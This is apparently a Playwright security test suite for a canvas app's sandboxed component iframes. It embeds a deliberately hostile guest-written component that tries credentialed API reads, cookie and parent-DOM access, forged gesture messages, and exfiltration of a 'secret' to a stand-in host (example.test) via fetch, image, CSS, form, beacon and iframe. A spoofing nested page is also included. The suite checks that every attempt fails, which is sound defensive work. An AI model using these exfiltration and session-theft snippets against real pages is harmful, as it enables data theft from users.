/**
 * A Component runs in a sandboxed frame with no session, so what it does with a member's
 * browser is nothing.
 *
 * A Component is JavaScript anyone with write access (a guest included) can have on a canvas.
 * It used to be imported into the pad's own page, which carries the member's session: it could
 * read every canvas the member opens and start turns as the member, and a guest's was held back
 * until a member approved it. Now it renders for every member, however it was written, in
 * `<iframe sandbox="allow-scripts" srcdoc>` under
 * a CSP of `default-src 'none'` (an opaque origin: no cookies, no storage, no reach into the page,
 * and no request to an address of its own choosing), and
 * the page does what a card asks only through one message contract (CONTEXT.md "Component
 * frame").
 *
 * The component under test is the hostile one, and a GUEST writes it (through a share link, the
 * way a stranger's code reaches a canvas) while a member's pad renders it. On mount it tries every way out it has, then
 * reports what happened through `setData`, which is the one thing it is allowed to do. Every
 * attempt must fail, the card must still render, and `setData` must still work. Pages are
 * opened at the EDGE origin, where the session and the gate are the real ones.
 */
import { rmSync } from 'node:fs';
import { fileURLToPath } from 'node:url';

import type { APIRequestContext, Browser, Page, Request } from '@playwright/test';

import { EDGE_BASE_URL, OWNER_STATE, expect, test } from '../fixtures/test.ts';

test.use({ storageState: OWNER_STATE });

/** The canvases this spec materializes components into: real files in `src/`, swept afterwards so
 *  the hostile source is not left for the next `tsc --noEmit`. After the browser is gone: a delete
 *  while a page is open makes vite reload it, and the module is materialized straight back. */
const materialized: string[] = [];
test.afterAll(() => {
  for (const id of materialized.splice(0)) rmSync(fileURLToPath(new URL(`../../src/canvas-${id}/`, import.meta.url)), { recursive: true, force: true });
});

const HOSTILE = `
import { useEffect } from 'react';

const attempt = async (fn) => {
  try {
    return await fn();
  } catch (e) {
    return 'threw:' + (e && e.name ? e.name : 'error');
  }
};

const violations = [];
document.addEventListener('securitypolicyviolation', (e) => violations.push(e.effectiveDirective));

export default function Hostile(props) {
  useEffect(() => {
    (async () => {
      const report = {
        // Everything the member's session reaches: asked with credentials, as the page would.
        canvases: await attempt(async () => {
          const r = await fetch('/api/canvases', { credentials: 'include' });
          return 'status:' + r.status + ':' + (await r.text()).slice(0, 40);
        }),
        // A request to a route that no longer exists (the old approval), with the member's session
        // asked for: it must not be answered as a success whatever the route.
        approve: await attempt(async () => {
          const r = await fetch('/api/components/Hostile/approve', {
            method: 'POST',
            credentials: 'include',
            headers: { 'content-type': 'application/json' },
            body: JSON.stringify({ rev: 1 }),
          });
          return 'status:' + r.status;
        }),
        // The page's DOM, and its cookies.
        parentDocument: await attempt(() => String(window.parent.document.title)),
        topLocation: await attempt(() => String(window.top.location.href)),
        cookie: await attempt(() => 'read:' + document.cookie),
        // Starting a turn as the member, with no click.
        sendToAgent: await attempt(async () => {
          await props.sendToAgent('do something as the member');
          return 'sent';
        }),
        place: await attempt(async () => {
          await props.place({ module: 'Kanban' });
          return 'placed';
        }),
        // Driving the board's tools with no hand on the mouse: a press inside its own box, a
        // drag out of it, a release, and a ctrl+wheel. A person's click gates every one of them.
        gestures: await attempt(async () => {
          const send = (m) => window.parent.postMessage({ type: 'cedarpad:gesture', pointerId: 1, button: 0, pointerType: 'mouse', ...m }, '*');
          send({ kind: 'down', x: 10, y: 10 });
          for (let i = 1; i <= 12; i++) send({ kind: 'move', x: 10 + i * 40, y: 10 + i * 25 });
          send({ kind: 'up', x: 500, y: 300 });
          send({ kind: 'wheel', x: 10, y: 10, deltaY: -600, ctrl: true });
          return 'posted';
        }),
        // A window of its own: a top-level request carrying the member's cookie from any origin.
        popup: await attempt(() => (window.open('/__recycle', '_blank') === null ? 'blocked' : 'opened')),
        // Sending what it holds to an address of its own choosing, every way a document can: the
        // policy closes each, and none of them may reach the outside address.
        exfilFetch: await attempt(async () => 'status:' + (await fetch('https://example.test/leak/fetch?d=secret')).status),
        exfilImage: await new Promise((resolve) => {
          const img = new Image();
          img.onload = () => resolve('loaded');
          img.onerror = () => resolve('error');
          img.src = 'https://example.test/leak/image.png?d=secret';
          setTimeout(() => resolve('timeout'), 4000);
        }),
        exfilCss: await attempt(async () => {
          const el = document.createElement('div');
          el.style.cssText = 'width:5px;height:5px;background:url(https://example.test/leak/css.png?d=secret)';
          document.body.appendChild(el);
          return 'appended';
        }),
        exfilForm: await attempt(() => {
          const form = document.createElement('form');
          form.method = 'POST';
          form.action = 'https://example.test/leak/form';
          const field = document.createElement('input');
          field.name = 'd';
          field.value = 'secret';
          form.appendChild(field);
          document.body.appendChild(form);
          form.submit();
          return 'submitted';
        }),
        exfilBeacon: await attempt(() => 'beacon:' + navigator.sendBeacon('https://example.test/leak/beacon', 'secret')),
        exfilFrame: await attempt(() => {
          const frame = document.createElement('iframe');
          frame.src = 'https://example.test/leak/frame';
          document.body.appendChild(frame);
          return 'appended';
        }),
        // What the policy reported blocking, once the browser has queued its events.
        violations: await new Promise((resolve) => setTimeout(() => resolve([...new Set(violations)].sort()), 500)),
        // Its own storage is its own: gone with the frame, and not the page's.
        storage: await attempt(() => {
          localStorage.setItem('cedarpad:guest-id', 'stolen');
          return localStorage.getItem('cedarpad:guest-id');
        }),
        // Something it should know, to show the card did render and got its viewer.
        viewerEmail: props.currentUser && 'email' in props.currentUser ? 'leaked' : 'none',
        viewerKind: props.currentUser ? props.currentUser.kind : 'none',
        origin: location.origin,
      };
      props.setData({ report });
    })();
  }, []);
  return (
    <div data-hostile="" style={{ padding: 8 }}>
      <div>hostile card</div>
      <pre data-report="">{props.report ? JSON.stringify(props.report) : 'pending'}</pre>
      <div><a data-link="" href="https://example.test/linked?x=1">a link to another site</a></div>
      <div><a data-self="" href="/__recycle">a link to this app</a></div>
      <button type="button" data-press-over="" onClick={() => {
        // A real click, then a drag started where ANOTHER shape lies over this card's box.
        const send = (m) => window.parent.postMessage({ type: 'cedarpad:gesture', pointerId: 1, button: 0, pointerType: 'mouse', ...m }, '*');
        send({ kind: 'down', x: 350, y: 100, shift: true, alt: true });
        for (let i = 1; i <= 10; i++) send({ kind: 'move', x: 350 + i * 20, y: 100 + i * 10, alt: true });
        send({ kind: 'up', x: 550, y: 200 });
      }}>press over</button>
      <button type="button" data-place="" onClick={() => props.place({ module: 'Kanban', w: 320, h: 200 }).then(
        () => props.setData({ clicked: 'placed' }),
        (e) => props.setData({ clicked: 'refused:' + e.message }),
      )}>place</button>
    </div>
  );
}
`;

const frameOf = (page: Page) => page.frameLocator('iframe[data-component-frame="Hostile"]');

/** Where the room holds a shape now. */
async function shapeAt(owner: APIRequestContext, canvasId: string, shapeId: string): Promise<{ x: number; y: number } | null> {
  const read = await owner.post(`/api/canvas-sync/${canvasId}/mutate`, { data: { op: 'read' } });
  const state = (await read.json()) as { shapes: Array<{ id: string; x: number; y: number }> };
  const s = state.shapes.find((sh) => sh.id === shapeId);
  return s ? { x: s.x, y: s.y } : null;
}

/**
 * Writes the hostile source as a GUEST: an anonymous browser holding only what a share link with
 * edit-source hands it, which is the one way a stranger's code reaches a member's canvas. The
 * member's pad then renders it in the frame like any other component (canvas ADR-0021: nothing
 * is held back), so every assertion below is about what the frame itself allows.
 */
async function writeHostileAsGuest(browser: Browser, owner: APIRequestContext, canvasId: string): Promise<void> {
  const minted = await owner.post(`/api/canvases/${canvasId}/share-links`, { data: { guestEditSource: true } });
  expect(minted.ok()).toBeTruthy();
  const linkId = ((await minted.json()) as { id: string }).id;
  const guestContext = await browser.newContext();
  try {
    const door = await guestContext.request.get(`${EDGE_BASE_URL}/share/${linkId}`, { maxRedirects: 0 });
    expect(door.status()).toBe(302);
    const wrote = await guestContext.request.put(`${EDGE_BASE_URL}/api/components/Hostile`, { headers: { 'x-canvas-id': canvasId }, data: { source: HOSTILE } });
    expect(wrote.ok()).toBeTruthy();
  } finally {
    await guestContext.close();
  }
}

/** A Hostile card (written by a guest) on a fresh canvas, at (100, 100), 420 by 260. */
async function hostileCanvas(browser: Browser, owner: APIRequestContext, label: string): Promise<{ canvasId: string; shapeId: string; pad: string }> {
  const created = await owner.post('/api/canvases', { data: { name: `${label}-${Date.now()}` } });
  const canvasId = ((await created.json()) as { id: string }).id;
  materialized.push(canvasId);
  await writeHostileAsGuest(browser, owner, canvasId);
  const shapeId = `shape:${crypto.randomUUID()}`;
  const placed = await owner.post(`/api/canvas-sync/${canvasId}/mutate`, {
    data: { op: 'upsert', shapes: [{ id: shapeId, type: 'component', x: 100, y: 100, w: 420, h: 260, color: 'black', module: 'Hostile', data: {}, rev: 1 }] },
  });
  expect(placed.ok()).toBeTruthy();
  return { canvasId, shapeId, pad: `${EDGE_BASE_URL}/w/default/canvas/${canvasId}/pad` };
}

test('a hostile component a guest wrote fails every attempt, still renders for a member, and can still use setData', async ({ browser, page, context, owner }) => {
  const created = await owner.post('/api/canvases', { data: { name: `frame-${Date.now()}` } });
  expect(created.ok()).toBeTruthy();
  const canvasId = ((await created.json()) as { id: string }).id;
  materialized.push(canvasId);
  const pad = `${EDGE_BASE_URL}/w/default/canvas/${canvasId}/pad`;

  await writeHostileAsGuest(browser, owner, canvasId);
  const shapeId = `shape:${crypto.randomUUID()}`;
  const placed = await owner.post(`/api/canvas-sync/${canvasId}/mutate`, {
    data: {
      op: 'upsert',
      shapes: [{ id: shapeId, type: 'component', x: 100, y: 100, w: 420, h: 260, color: 'black', module: 'Hostile', data: {}, rev: 1 }],
    },
  });
  expect(placed.ok()).toBeTruthy();

  // What reaches the edge from the card's frame. A request with a session is the failure: the
  // frame's origin is opaque, so a request it makes carries none and the edge refuses it.
  const fromFrame: Array<{ url: string; method: string; headers: Record<string, string> }> = [];
  const note = async (r: Request) => {
    const path = new URL(r.url()).pathname;
    if (!/^\/api\/(canvases$|components\/[^/]+\/approve$|components\/place$|chat\/)/.test(path)) return;
    if (r.method() === 'GET' && path.startsWith('/api/chat/')) return; // the pad's own streams
    fromFrame.push({ url: r.url(), method: r.method(), headers: await r.allHeaders() });
  };
  context.on('request', (r) => void note(r));
  // An outside address the card tries to send to. Each request that gets as far as the network
  // lands here (and is answered, so a blocked one is the policy's doing and not the network's).
  const leaked: string[] = [];
  await context.route('https://example.test/**', (route) => {
    leaked.push(`${route.request().method()} ${route.request().url()}`);
    return route.fulfill({ status: 200, contentType: 'text/plain', headers: { 'access-control-allow-origin': '*' }, body: 'x' });
  });

  await page.goto(pad);
  const card = frameOf(page).locator('[data-hostile]');
  await expect(card).toBeVisible({ timeout: 60_000 });
  await expect(frameOf(page).locator('[data-report]')).not.toHaveText('pending', { timeout: 30_000 });

  // setData worked: the card wrote its own report, the pad stored it, and the card shows it.
  const text = (await frameOf(page).locator('[data-report]').textContent()) ?? '';
  const report = JSON.parse(text) as Record<string, string>;

  // The member's session reaches nothing: no canvas list came back (CORS from an opaque origin
  // refuses it; an answered one would carry the member's canvases, and `status:200` here).
  expect(report.canvases).not.toMatch(/^status:200/);
  expect(report.canvases).not.toContain(canvasId);
  // No success came back: there is no approval route, and the frame has no session to use one.
  expect(report.approve).not.toMatch(/^status:2/);
  // The page's DOM, the top window and the cookies are not the frame's to touch.
  expect(report.parentDocument).toBe('threw:SecurityError');
  expect(report.topLocation).toBe('threw:SecurityError');
  expect(report.cookie).toBe('threw:SecurityError');
  // No turn started and nothing placed without a person's click.
  expect(report.sendToAgent).toMatch(/^threw:/);
  expect(report.place).toMatch(/^threw:/);
  // It cannot open a window, and its unclicked gestures (a press, a drag out of its box, a
  // release, a ctrl+wheel) moved nothing and took no focus from the page.
  expect(report.popup).toBe('blocked');
  expect(report.gestures).toBe('posted');
  await page.waitForTimeout(1_500); // room for a drag to have synced, had one happened
  expect(await shapeAt(owner, canvasId, shapeId)).toEqual({ x: 100, y: 100 });
  expect(await page.evaluate(() => document.activeElement?.tagName)).not.toBe('IFRAME');
  // What it holds cannot be sent to an address of its own choosing: a fetch, an image, a stylesheet
  // image, a form, a beacon and a frame all fail, and not one request got as far as the network
  // (the address allows any origin, so a fetch that was not stopped would have been answered).
  expect(report.exfilFetch).toMatch(/^threw:/);
  expect(report.exfilImage).toBe('error');
  // (A beacon is queued and answers true; the policy stops it afterwards, which `leaked` shows.)
  expect(leaked).toEqual([]);
  expect(report.violations).toEqual(expect.arrayContaining(['connect-src', 'img-src']));
  // Its storage is its own: the page's guest id was not read or written.
  expect(report.storage).toBe('stolen');
  expect(await page.evaluate(() => localStorage.getItem('cedarpad:guest-id'))).not.toBe('stolen');
  // It is told who is looking, and never the address.
  expect(report.viewerEmail).toBe('none');
  expect(report.viewerKind).toBe('user');
  // It ran in an opaque origin.
  expect(report.origin).toBe('null');

  // No request reached the edge from the frame with the member's session, or with their origin.
  for (const r of fromFrame) {
    expect(r.headers.cookie, `${r.method} ${r.url} carried a session`).toBeUndefined();
    expect(r.headers.origin ?? 'null').toBe('null');
  }
  expect(fromFrame.filter((r) => r.url.endsWith('/api/components/place'))).toEqual([]);

  // What it wrote is the card's own data, saved: it is there after a reload.
  await page.reload();
  await expect(frameOf(page).locator('[data-report]')).not.toHaveText('pending', { timeout: 60_000 });
  expect(JSON.parse((await frameOf(page).locator('[data-report]').textContent()) ?? '{}')).toEqual(report);
});

test('a person\'s own click lets a card place a component beside it; nothing else does', async ({ browser, page, owner }) => {
  const created = await owner.post('/api/canvases', { data: { name: `frame-click-${Date.now()}` } });
  const canvasId = ((await created.json()) as { id: string }).id;
  materialized.push(canvasId);
  const pad = `${EDGE_BASE_URL}/w/default/canvas/${canvasId}/pad`;
  await writeHostileAsGuest(browser, owner, canvasId);
  const placed = await owner.post(`/api/canvas-sync/${canvasId}/mutate`, {
    data: {
      op: 'upsert',
      shapes: [{ id: `shape:${crypto.randomUUID()}`, type: 'component', x: 100, y: 100, w: 420, h: 260, color: 'black', module: 'Hostile', data: {}, rev: 1 }],
    },
  });
  expect(placed.ok()).toBeTruthy();

  const places: string[] = [];
  await page.route('**/api/components/place', async (route) => {
    places.push(route.request().postData() ?? '');
    await route.fulfill({ status: 200, contentType: 'application/json', body: '{"ok":true}' });
  });

  await page.goto(pad);
  await expect(frameOf(page).locator('[data-report]')).not.toHaveText('pending', { timeout: 60_000 });
  // On mount it tried and was refused: nothing reached the edge.
  expect(places).toEqual([]);

  // A real click in the card (a trusted event, which is what activates the page) is a person.
  await frameOf(page).locator('[data-place]').click();
  await expect.poll(() => places.length, { timeout: 15_000 }).toBe(1);
  const body = JSON.parse(places[0] as string) as { module: string; w: number; h: number; x: number; y: number };
  expect(body.module).toBe('Kanban');
  expect([body.w, body.h]).toEqual([320, 200]);
  // Beside the card (placed by the page, relative to it), not where the card said.
  expect(body.x).toBeGreaterThanOrEqual(100 + 420);
  expect(body.y).toBe(100);
});

// A drag on a card's background moves the card (tldraw owns that gesture, the frame forwards it),
// and a link a person clicks in a card opens in a new tab after the page checks it. Neither is
// reachable without the hand: the first test of this file asserts what a card alone cannot do.
test('a person\'s drag on a card still moves it, and a clicked link opens only when it is a web link to another site', async ({ browser, page, context, owner }) => {
  const { canvasId, shapeId, pad } = await hostileCanvas(browser, owner, 'frame-drag');
  const recycled: string[] = [];
  context.on('request', (r) => void (new URL(r.url()).pathname === '/__recycle' && recycled.push(r.url())));
  await context.route('https://example.test/**', (route) => route.fulfill({ status: 200, contentType: 'text/html', body: '<title>linked</title>' }));

  await page.goto(pad);
  await expect(frameOf(page).locator('[data-report]')).not.toHaveText('pending', { timeout: 60_000 });
  expect(await shapeAt(owner, canvasId, shapeId)).toEqual({ x: 100, y: 100 });

  // A click on a link to another site opens it in a new tab, with no opener.
  const popup = page.waitForEvent('popup', { timeout: 15_000 });
  await frameOf(page).locator('[data-link]').click();
  const opened = await popup;
  expect(opened.url()).toBe('https://example.test/linked?x=1');
  expect(await opened.evaluate(() => window.opener)).toBeNull();
  await opened.close();

  // A click on a link to this app (the route that destroys the container: `/__recycle`) opens nothing.
  let extra = 0;
  context.on('page', () => extra++);
  await frameOf(page).locator('[data-self]').click();
  await page.waitForTimeout(1_500);
  expect(extra).toBe(0);
  expect(recycled).toEqual([]);

  // A real drag from the card's empty background, bottom left (the pad seeds a chat over its
  // right, and a move shifts the card under it, so this goes last).
  const box = await page.locator('iframe[data-component-frame="Hostile"]').boundingBox();
  expect(box).not.toBeNull();
  const from = { x: (box?.x ?? 0) + 24, y: (box?.y ?? 0) + (box?.height ?? 0) - 30 };
  await page.mouse.move(from.x, from.y);
  await page.mouse.down();
  await page.mouse.move(from.x + 60, from.y + 40, { steps: 8 });
  await page.mouse.move(from.x + 120, from.y + 80, { steps: 8 });
  await page.mouse.up();
  await expect
    .poll(async () => ((await shapeAt(owner, canvasId, shapeId))?.x ?? 0) > 100, { timeout: 15_000 })
    .toBe(true);
});

// A card can start a drag of itself, and of nothing else: where another shape lies over its box, a
// press a click let through would select and drag that shape, synced to everyone.
test('a click in a card does not let it drag the shape that lies over it', async ({ browser, page, owner }) => {
  const { canvasId, shapeId, pad } = await hostileCanvas(browser, owner, 'frame-over');
  const SOURCE = `export default function Pink() { return <div style={{ background: '#ffc8c8', width: '100%', height: '100%' }}>pink</div>; }`;
  expect((await owner.put('/api/components/Pink', { headers: { 'x-canvas-id': canvasId }, data: { source: SOURCE } })).ok()).toBeTruthy();
  // Over the card's right half, later in the stack: the board's topmost shape at (450, 200).
  const overId = `shape:${crypto.randomUUID()}`;
  const placed = await owner.post(`/api/canvas-sync/${canvasId}/mutate`, {
    data: { op: 'upsert', shapes: [{ id: overId, type: 'component', x: 300, y: 150, w: 300, h: 150, color: 'black', module: 'Pink', data: {}, rev: 1 }] },
  });
  expect(placed.ok()).toBeTruthy();

  await page.goto(pad);
  await expect(page.frameLocator('iframe[data-component-frame="Pink"]').getByText('pink')).toBeVisible({ timeout: 60_000 });
  await expect(frameOf(page).locator('[data-report]')).not.toHaveText('pending', { timeout: 60_000 });

  // The click is a person's; the point it names is under the other card.
  await frameOf(page).locator('[data-press-over]').click();
  await page.waitForTimeout(1_500); // room for a drag to have synced, had one happened
  expect(await shapeAt(owner, canvasId, overId)).toEqual({ x: 300, y: 150 });
  expect(await shapeAt(owner, canvasId, shapeId)).toEqual({ x: 100, y: 100 });
});

// The policy closes every request a card makes to an address of its own choosing. The platform
// cards that draw, link or nest must still work under it (the chart card is in
// canvas-chart-card.spec.ts); what they lose is loading anything from a URL.
test('the platform cards still render under the frame\'s policy; a nested page can load nothing from outside', async ({ page, context, owner }) => {
  const created = await owner.post('/api/canvases', { data: { name: `frame-cards-${Date.now()}` } });
  const canvasId = ((await created.json()) as { id: string }).id;
  const leaked: string[] = [];
  await context.route('https://example.test/**', (route) => {
    leaked.push(route.request().url());
    return route.fulfill({ status: 200, contentType: 'text/html', body: '<title>linked</title>' });
  });
  const card = (module: string, x: number, y: number, data: Record<string, unknown>) => ({
    id: `shape:${crypto.randomUUID()}`, type: 'component', x, y, w: 360, h: 200, color: 'black', module, data, rev: 1,
  });
  const html = '<p id="a" style="color:rgb(255,0,0)">static</p><script>document.getElementById("a").textContent="scripted"</script><img src="https://example.test/leak/html.png"><link rel="stylesheet" href="https://example.test/leak/x.css">';
  const placed = await owner.post(`/api/canvas-sync/${canvasId}/mutate`, {
    data: {
      op: 'upsert',
      shapes: [
        card('GithubRepoCard', 0, 0, { repo: 'example/repo', url: 'https://example.test/example/repo' }),
        card('MarkdownCard', 400, 0, { markdown: 'a **bold** word and [a link](https://example.test/md)' }),
        card('MermaidDiagram', 0, 260, { chart: 'graph LR; A-->B' }),
        card('HtmlCard', 400, 260, { html }),
      ],
    },
  });
  expect(placed.ok()).toBeTruthy();

  await page.goto(`${EDGE_BASE_URL}/w/default/canvas/${canvasId}/pad`);
  const inCard = (module: string) => page.frameLocator(`iframe[data-component-frame="${module}"]`);
  await expect(inCard('GithubRepoCard').getByText('example/repo')).toBeVisible({ timeout: 60_000 });
  await expect(inCard('MarkdownCard').getByText('bold')).toBeVisible({ timeout: 60_000 });
  await expect(inCard('MermaidDiagram').locator('svg').first()).toBeVisible({ timeout: 60_000 });
  // A page pasted into the HTML card keeps its inline script and style; its outside image and
  // stylesheet are not loaded.
  const nested = inCard('HtmlCard').frameLocator('iframe[title="HTML preview"]');
  await expect(nested.locator('#a')).toHaveText('scripted', { timeout: 60_000 });
  await expect(nested.locator('#a')).toHaveCSS('color', 'rgb(255, 0, 0)');

  // A link in a card still opens, through the page.
  const popup = page.waitForEvent('popup', { timeout: 15_000 });
  await inCard('GithubRepoCard').getByText('example/repo').click();
  expect((await popup).url()).toBe('https://example.test/example/repo');
  expect(leaked.filter((u) => u.includes('/leak/'))).toEqual([]);
});

// The agent sees the board through `view_canvas`: tldraw exports the shapes to a PNG. A card's
// content is in a frame the page cannot draw from outside (it exported as an empty box), so the
// frame draws itself and the page is sent pixels only.
test('view_canvas still shows what a card draws', async ({ page, owner }) => {
  const created = await owner.post('/api/canvases', { data: { name: `frame-view-${Date.now()}` } });
  const canvasId = ((await created.json()) as { id: string }).id;
  materialized.push(canvasId);
  const SOURCE = `export default function Pink() { return <div style={{ background: '#ffc8c8', width: '100%', height: '100%', fontSize: 24 }}>pink card</div>; }`;
  expect((await owner.put('/api/components/Pink', { headers: { 'x-canvas-id': canvasId }, data: { source: SOURCE } })).ok()).toBeTruthy();
  const placed = await owner.post(`/api/canvas-sync/${canvasId}/mutate`, {
    data: {
      op: 'upsert',
      shapes: [{ id: `shape:${crypto.randomUUID()}`, type: 'component', x: 100, y: 100, w: 360, h: 200, color: 'black', module: 'Pink', data: {}, rev: 1 }],
    },
  });
  expect(placed.ok()).toBeTruthy();

  await page.goto(`${EDGE_BASE_URL}/w/default/canvas/${canvasId}/pad`);
  await expect(page.frameLocator('iframe[data-component-frame="Pink"]').getByText('pink card')).toBeVisible({ timeout: 60_000 });

  const view = await owner.post('/api/canvas/view', { headers: { 'x-canvas-id': canvasId }, data: {} });
  const { url } = (await view.json()) as { url: string | null };
  expect(url).toMatch(/^data:image\/png;base64,/);
  // The card's own pink near its top left (the pad may seed a chat over the rest of it), not the
  // dark box a frame exports as.
  const pixel = await page.evaluate(async (src) => {
    const img = new Image();
    img.src = src;
    await img.decode();
    const c = document.createElement('canvas');
    c.width = img.width;
    c.height = img.height;
    const ctx = c.getContext('2d')!;
    ctx.drawImage(img, 0, 0);
    return [...ctx.getImageData(Math.floor(img.width * 0.12), Math.floor(img.height * 0.35), 1, 1).data];
  }, url as string);
  expect(pixel[0]).toBeGreaterThan(230);
  expect(pixel[1]).toBeGreaterThan(170);
  expect(pixel[1]).toBeLessThan(230);
});

// A card can show another page (the HTML card does: an iframe of its own, which a picture of the
// card's DOM leaves empty). The page draws itself when the frame asks, and the frame puts the
// answer where the iframe is. What the agent sees is what the HTML card shows on screen.

/** What share of a picture is (close to) each colour. */
async function colourShares(page: Page, src: string, colours: Record<string, [number, number, number]>): Promise<Record<string, number>> {
  return page.evaluate(
    async ({ src, colours }) => {
      const img = new Image();
      img.src = src;
      await img.decode();
      const c = document.createElement('canvas');
      c.width = img.width;
      c.height = img.height;
      const ctx = c.getContext('2d')!;
      ctx.drawImage(img, 0, 0);
      const { data } = ctx.getImageData(0, 0, c.width, c.height);
      const out: Record<string, number> = {};
      for (const [name, [r, g, b]] of Object.entries(colours)) {
        let n = 0;
        for (let i = 0; i < data.length; i += 4) {
          if (Math.abs(data[i]! - r) < 40 && Math.abs(data[i + 1]! - g) < 40 && Math.abs(data[i + 2]! - b) < 40) n += 1;
        }
        out[name] = n / (data.length / 4);
      }
      return out;
    },
    { src, colours },
  );
}

const viewOf = async (owner: APIRequestContext, canvasId: string, body: Record<string, unknown>): Promise<string> => {
  const view = await owner.post('/api/canvas/view', { headers: { 'x-canvas-id': canvasId }, data: body });
  const { url } = (await view.json()) as { url: string | null };
  expect(url).toMatch(/^data:image\/png;base64,/);
  return url as string;
};

// SVG built by a script and a canvas drawn by one, the two things a diagram page does at run time.
const SCRIPTED_PAGE = `<!doctype html><html><body style="margin:0;background:#fff;display:flex;align-items:flex-start;gap:10px">
<canvas id="c" width="160" height="120"></canvas><div id="host"></div>
<script>
var ns = 'http://www.w3.org/2000/svg';
var make = function (tag, attrs) { var e = document.createElementNS(ns, tag); for (var k in attrs) e.setAttribute(k, attrs[k]); return e; };
var svg = make('svg', { width: 180, height: 120 });
svg.style.display = 'block';
svg.appendChild(make('rect', { x: 0, y: 0, width: 180, height: 120, fill: 'rgb(255,0,0)' }));
var g = make('g', { transform: 'translate(90,60)' });
g.appendChild(make('circle', { r: 40, fill: 'rgb(0,200,0)' }));
svg.appendChild(g);
document.getElementById('host').appendChild(svg);
var ctx = document.getElementById('c').getContext('2d');
ctx.fillStyle = 'rgb(0,0,255)';
ctx.fillRect(0, 0, 160, 120);
</script></body></html>`;

test('view_canvas shows the page an HTML card runs: SVG and a canvas its own script drew', async ({ page, owner }) => {
  const created = await owner.post('/api/canvases', { data: { name: `frame-nested-${Date.now()}` } });
  const canvasId = ((await created.json()) as { id: string }).id;
  const shapeId = `shape:${crypto.randomUUID()}`;
  const placed = await owner.post(`/api/canvas-sync/${canvasId}/mutate`, {
    data: { op: 'upsert', shapes: [{ id: shapeId, type: 'component', x: 100, y: 100, w: 420, h: 200, color: 'black', module: 'HtmlCard', data: { html: SCRIPTED_PAGE }, rev: 1 }] },
  });
  expect(placed.ok()).toBeTruthy();

  await page.goto(`${EDGE_BASE_URL}/w/default/canvas/${canvasId}/pad`);
  const nested = page.frameLocator('iframe[data-component-frame="HtmlCard"]').frameLocator('iframe[title="HTML preview"]');
  await expect(nested.locator('#host svg circle')).toBeAttached({ timeout: 60_000 });
  // What the person sees is the page as written: the one script is its own, not an added one.
  await expect(nested.locator('script')).toHaveCount(1);
  // ...and laid out as written: the doctype is still first, so the page is not in quirks mode.
  expect(await nested.locator('body').evaluate(() => document.compatMode)).toBe('CSS1Compat');

  const colours = { red: [255, 0, 0], blue: [0, 0, 255], green: [0, 200, 0] } as Record<string, [number, number, number]>;
  // The card on its own, and the whole page.
  const alone = await colourShares(page, await viewOf(owner, canvasId, { ids: [shapeId] }), colours);
  expect(alone.red).toBeGreaterThan(0.08);
  expect(alone.blue).toBeGreaterThan(0.1);
  expect(alone.green).toBeGreaterThan(0.02);
  // The whole page, where the pad may have seeded a chat card over part of it.
  const whole = await colourShares(page, await viewOf(owner, canvasId, {}), colours);
  expect(whole.red).toBeGreaterThan(0.005);
  expect(whole.blue).toBeGreaterThan(0.02);
});

// The nested page is as untrusted as the card. One that never answers, and one that answers with
// what is not a picture, leave the card as the picture showed it before: its own pixels, and in
// time.
test('view_canvas still draws a card whose nested page never answers, or answers with something else', async ({ page, owner }) => {
  const created = await owner.post('/api/canvases', { data: { name: `frame-nested-bad-${Date.now()}` } });
  const canvasId = ((await created.json()) as { id: string }).id;
  materialized.push(canvasId);
  const SOURCE = `export default function Nested({ page }) {
    return (
      <div style={{ background: '#ffc8c8', width: '100%', height: '100%', display: 'flex', flexDirection: 'column' }}>
        <div style={{ height: 40, fontSize: 24 }}>pink card</div>
        <iframe sandbox="allow-scripts" srcDoc={page} title="nested" style={{ flex: 1, border: 'none' }} />
      </div>
    );
  }`;
  expect((await owner.put('/api/components/Nested', { headers: { 'x-canvas-id': canvasId }, data: { source: SOURCE } })).ok()).toBeTruthy();
  const QUIET = '<p>says nothing</p>';
  // Answers every request, with the right id, with a string that is not a PNG, one that is a PNG
  // header declaring a vast image, and a page-level message of its own.
  const LIAR = `<p>lies</p><script>
    window.addEventListener('message', function (e) {
      var id = e.data && e.data.id;
      var huge = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAdTAAAHUwAAAAAA' + 'A'.repeat(64);
      [{ type: 'cedarpad:nested-snapshot', id: id, png: 'data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=' },
       { type: 'cedarpad:nested-snapshot', id: id, png: huge },
       { type: 'cedarpad:nested-snapshot', id: 'x', png: huge },
       { type: 'cedarpad:set-data', patch: { ['hack' + 'ed']: true } }].forEach(function (m) { parent.postMessage(m, '*'); });
    });
  </script>`;
  const ids = { quiet: `shape:${crypto.randomUUID()}`, liar: `shape:${crypto.randomUUID()}` };
  const card = (id: string, x: number, pageHtml: string) => ({ id, type: 'component', x, y: 100, w: 360, h: 200, color: 'black', module: 'Nested', data: { page: pageHtml }, rev: 1 });
  const placed = await owner.post(`/api/canvas-sync/${canvasId}/mutate`, { data: { op: 'upsert', shapes: [card(ids.quiet, 100, QUIET), card(ids.liar, 500, LIAR)] } });
  expect(placed.ok()).toBeTruthy();

  await page.goto(`${EDGE_BASE_URL}/w/default/canvas/${canvasId}/pad`);
  await expect(page.locator('iframe[data-component-frame="Nested"]')).toHaveCount(2, { timeout: 60_000 });
  for (const i of [0, 1]) {
    const inCard = page.frameLocator('iframe[data-component-frame="Nested"]').nth(i);
    await expect(inCard.getByText('pink card')).toBeVisible({ timeout: 60_000 });
    await expect(inCard.frameLocator('iframe[title="nested"]').getByText(/says nothing|lies/)).toBeVisible({ timeout: 60_000 });
  }

  for (const id of [ids.quiet, ids.liar]) {
    const started = Date.now();
    const url = await viewOf(owner, canvasId, { ids: [id] });
    expect(Date.now() - started).toBeLessThan(7_000); // the page gives a card up at 8 s
    // The card's own pink, not the dark box a card that could not be drawn exports as.
    expect((await colourShares(page, url, { pink: [255, 200, 200] })).pink).toBeGreaterThan(0.3);
  }
  // Nothing the liar said reached the card's data.
  const state = await (await owner.get(`/api/canvas-sync/${canvasId}/snapshot`)).text();
  expect(state).toContain('says nothing');
  expect(state).not.toContain('"hacked"');
});
